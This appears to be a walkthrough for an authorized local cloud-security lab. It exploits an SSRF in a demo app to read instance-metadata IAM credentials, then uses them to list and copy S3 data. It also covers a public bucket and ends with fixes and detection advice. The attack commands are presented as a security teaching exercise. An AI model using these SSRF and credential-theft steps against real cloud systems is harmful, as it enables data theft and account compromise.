# Walkthrough (authorized lab)

## 0. Start the lab

```bash
docker compose up -d
cd terraform && terraform init && terraform apply -auto-approve && cd ..
```

## 1. Confirm the app

```bash
curl 'http://127.0.0.1:5000/'
curl 'http://127.0.0.1:5000/fetch?url=https://example.com' | head
```

## 2. SSRF to metadata (IMDS)

The app fetches any URL you give it. Point it at the instance metadata endpoint:

```bash
curl 'http://127.0.0.1:5000/fetch?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/'
# -> demo-role

curl 'http://127.0.0.1:5000/fetch?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/demo-role'
# -> JSON with AccessKeyId / SecretAccessKey / Token
```

**Impact:** in real AWS this leaks the instance role's temporary credentials (IMDSv1). With IMDSv2, a PUT-issued session token is required, which blocks simple SSRF GETs.

## 3. Use the stolen creds

Export the leaked values (LocalStack accepts them) and enumerate S3:

```bash
export AWS_ACCESS_KEY_ID=ASIADEMOLOCALSTACK
export AWS_SECRET_ACCESS_KEY=demosecretlocalstack
export AWS_SESSION_TOKEN=demotokenlocalstack
export AWS_DEFAULT_REGION=us-east-1

aws --endpoint-url=http://localhost:4566 s3 ls
aws --endpoint-url=http://localhost:4566 s3 cp s3://vulnlab-sensitive-data/secret.txt -
```

Because the role policy is `s3:*` on `*`, the stolen creds have broad access (data theft / tamper).

## 4. Public bucket misconfiguration

The `vulnlab-public-assets` bucket is intentionally public:

```bash
aws --endpoint-url=http://localhost:4566 s3 ls s3://vulnlab-public-assets --no-sign-request
aws --endpoint-url=http://localhost:4566 s3api get-bucket-acl --bucket vulnlab-public-assets
```

**Impact:** unauthenticated data exposure.

## 5. What to report / fix

- SSRF: enforce URL allowlist, block link-local/metadata IPs, require IMDSv2 (`HttpTokens=required`, hop limit 1), egress-restrict the workload.
- IAM: least privilege (scoped bucket ARNs/actions), no wildcards.
- S3: Block Public Access on, least-privilege bucket policies, no public ACLs.
- Detect: alert on metadata-URL access in app logs; alert on public ACL/policy changes and anomalous role S3 use (see `detections/`).
